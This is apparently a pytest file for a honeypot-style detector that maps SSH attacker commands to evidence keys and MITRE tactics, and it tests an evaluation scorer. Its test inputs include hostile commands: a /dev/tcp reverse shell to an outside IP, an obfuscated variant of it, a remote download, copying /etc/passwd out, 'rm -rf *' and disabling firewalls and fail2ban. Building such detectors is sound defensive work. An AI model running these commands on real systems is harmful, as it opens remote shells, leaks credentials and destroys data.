"""What the rule layer says about the ways real sessions do things.

Every line here is written for the test; the idioms are ones that sessions
labelled by outside experts showed the rules missing or misreading.
"""

import json

import pytest

from app.ai.mitre_mapper import mitre_mapper
from app.ai.nlp_engine import nlp_engine
from app.ai.verdict import collect_evidence, is_loopback, rule_verdict
from app.tools import eval_expert_tactics as scorer


def keys(*lines):
    return {item["key"] for item in nlp_engine.analyze_commands(list(lines), protocol="ssh")["evidence"]}


def tactics(*lines):
    data = {"commands": list(lines), "protocol": "ssh"}
    return set(mitre_mapper.map_evidence(collect_evidence(nlp_engine.analyze_commands(list(lines), protocol="ssh"), data))["tactic_ids"])


@pytest.mark.parametrize("line", [
    "scp -t /tmp/", "scp -tr /usr/local/bin/", "/usr/bin/scp -r -t /var/tmp", "cat > /tmp/x", "/usr/bin/cat > /usr/libexec/abcdef",
    "cat - > /dev/shm/x", "/usr/bin/tee /usr/local/bin/abcdef > /dev/null", "/usr/bin/tar Pxvf -", "head -c 3400000 > /tmp/x",
    "dd of=/tmp/x bs=1M",
])
def test_a_file_pushed_down_the_connection_is_a_tool_transfer(line):
    assert "file_receive" in keys(line)


@pytest.mark.parametrize("line", [
    "cat /etc/hostname", "cat a > b", "cat < a > b", "echo x | cat > b", "echo x | tee b", "tar xf a.tar", "cat a | tar xf -",
    "head -c 20 a > b", "head -n 1 a", "dd if=/dev/zero of=/tmp/x count=1", "cat > /dev/null",
])
def test_copying_what_is_already_here_is_not(line):
    assert "file_receive" not in keys(line)


def test_the_far_end_of_a_copy_out_is_the_data_leaving():
    assert "exfil_copy" in keys("scp -f /etc/passwd")


@pytest.mark.parametrize("line, expected", [
    ("/usr/.work/work32 root abc", "run_dropped_file"), ("/root/2", "run_dropped_file"), ("./x", "run_dropped_file"),
    ("perl /tmp/bot.pl", "run_dropped_file"), ("python v.py", "run_dropped_file"),
    ("killall -9 xmrig", "process_kill"), ("pkill -f kdevtmpfsi", "process_kill"), ("pkill fail2ban", "defence_disable"),
    ("reboot", "system_shutdown"), ("/etc/init.d/iptables stop", "firewall_disable"), ("SuSEfirewall2 stop", "firewall_disable"),
    ("rm -rf *", "file_deletion"), ("rm -f bins.sh", "file_deletion"), ("rm -rf /tmp/*", "file_deletion"),
    ("which awk", "software_discovery"), ("wget", "software_discovery"), ("curl --version", "software_discovery"),
    ("dpkg -l", "software_discovery"), ("dmesg", "system_info"), ("cat /proc/mounts", "system_info"),
    ("sysctl net.ipv4.ip_forward", "system_info"), ("cat /proc/net/tcp", "network_connections"),
    ("python -c 'import urllib2;print urllib2.urlopen(\"http://198.51.100.7/a\").read()'", "download"),
])
def test_an_idiom_is_recognised(line, expected):
    assert expected in keys(line)


@pytest.mark.parametrize("line, unwanted", [
    ("/usr/bin/id", "run_dropped_file"), ("/bin/ls -l", "run_dropped_file"), ("/usr/local/bin/tool", "run_dropped_file"),
    ("python3 --version", "run_dropped_file"), ("kill -l", "process_kill"), ("kill -0 12", "process_kill"),
    ("wget http://198.51.100.7/a", "software_discovery"), ("rm notes.txt", "file_deletion"),
    ("sysctl -w vm.nr_hugepages=128", "system_info"), ("echo x | passwd | bash", "pipe_to_shell"),
])
def test_what_only_looks_like_one_is_not(line, unwanted):
    assert unwanted not in keys(line)


def test_asking_for_an_applet_that_does_not_exist_is_checking_for_a_decoy():
    assert "TA0007" in tactics("/bin/busybox ABCDE")


# -- a connection opened by the shell ---------------------------------------

def attempt(host, **more):
    return {"events": [{"event_type": "outbound_connection_attempt", "host": host, "port": 4444, **more}], "protocol": "ssh"}


def test_a_connection_the_shell_opened_is_a_reverse_shell_even_when_the_text_hides_it():
    commands = ["h=198.51.100.7; t=/dev/tcp; exec 5<>$t/$h/4444"]
    data = {"commands": commands, **attempt("198.51.100.7")}
    verdict = rule_verdict(nlp_engine.analyze_commands(commands, protocol="ssh"), data)
    assert "reverse_shell" in {item["key"] for item in verdict.evidence}


def test_the_text_and_the_event_are_one_piece_of_evidence():
    commands = ["bash -i >& /dev/tcp/198.51.100.7/4444 0>&1"]
    result = nlp_engine.analyze_commands(commands, protocol="ssh")
    alone = rule_verdict(result, {"commands": commands, "protocol": "ssh"})
    both = rule_verdict(result, {"commands": commands, **attempt("198.51.100.7")})
    assert (both.confidence, both.supporting) == (alone.confidence, alone.supporting)


@pytest.mark.parametrize("host", ["127.0.0.1", "localhost", "::1", "0.0.0.0", "", None])
def test_checking_a_port_on_the_host_itself_is_not(host):
    assert is_loopback(host)
    assert not rule_verdict({"evidence": []}, attempt(host)).evidence


# -- the scorer ---------------------------------------------------------------

def test_labels_are_read_as_the_corpus_writes_them():
    assert scorer.labels_of("Discovery - 2 -- Defense Evasion - 5") == [(2, "Discovery"), (5, "Defense Evasion")]
    assert scorer.statements("a -b ; c | d && e || f ;") == ["a -b", "c", "d", "e", "f"]


def test_one_campaign_is_never_on_both_sides_of_the_split():
    one = 'cd /tmp ; wget http://198.51.100.7/a1.sh ; echo "root:first" | chpasswd'
    two = 'cd /var ; wget http://203.0.113.9/b22.sh ; echo "root:second" | chpasswd'
    assert scorer.family(one) == scorer.family(two)
    assert scorer.held_out(one) == scorer.held_out(two)


def test_scores_count_hits_misses_and_inventions():
    table = scorer.scores([({"Discovery"}, {"Discovery"}), ({"Discovery"}, set()), (set(), {"Impact"})])
    assert table["per_tactic"]["Discovery"] == {"support": 2, "precision": 1.0, "recall": 0.5, "f1": 0.667}
    assert table["per_tactic"]["Impact"]["precision"] == 0.0
    assert table["sessions_exactly_right"] == 0.333


def test_the_report_gives_both_filings_and_no_session_text(tmp_path, capsys, monkeypatch):
    corpus = {
        str(n): {"session": f"uname -a ; cd /d{n} ; {program} ; chmod 777 marker{n}", "labels": "Discovery - 0 -- Execution - 3"}
        for n, program in enumerate(["id", "w", "ls", "ps", "free", "who", "last", "top", "df", "nproc", "lscpu", "env"])
    }
    source, out = tmp_path / "corpus.json", tmp_path / "report.json"
    source.write_text(json.dumps(corpus))
    monkeypatch.setattr("sys.argv", ["eval", "--corpus", str(source), "--out", str(out)])
    scorer.main()
    text = out.read_text()
    report = json.loads(text)
    assert report["all"]["as_attack_files_it"]["per_tactic"]["Defense Evasion"]["precision"] == 0.0
    assert report["all"]["as_the_corpus_files_it"]["sessions_exactly_right"] == 1.0
    assert report["all"]["as_attack_files_it"]["sessions"] == 12
    assert "marker" not in text and "marker" not in capsys.readouterr().out


@pytest.mark.parametrize("via, key", [("ssh", "remote_login"), ("telnet", "remote_login"), ("nc", "reverse_shell"),
                                      ("/dev/tcp", "reverse_shell"), ("ftp", None), ("rsync", None)])
def test_what_the_connection_was_made_with_says_what_it_was_for(via, key):
    found = {item["key"] for item in rule_verdict({"evidence": []}, attempt("10.0.0.7", via=via)).evidence}
    assert found == ({key} if key else set())


def test_logging_in_elsewhere_is_one_piece_of_evidence_with_the_command():
    commands = ["ssh root@10.0.0.7"]
    result = nlp_engine.analyze_commands(commands, protocol="ssh")
    alone = rule_verdict(result, {"commands": commands, "protocol": "ssh"})
    both = rule_verdict(result, {"commands": commands, **attempt("10.0.0.7", via="ssh")})
    assert (both.confidence, both.supporting) == (alone.confidence, alone.supporting)
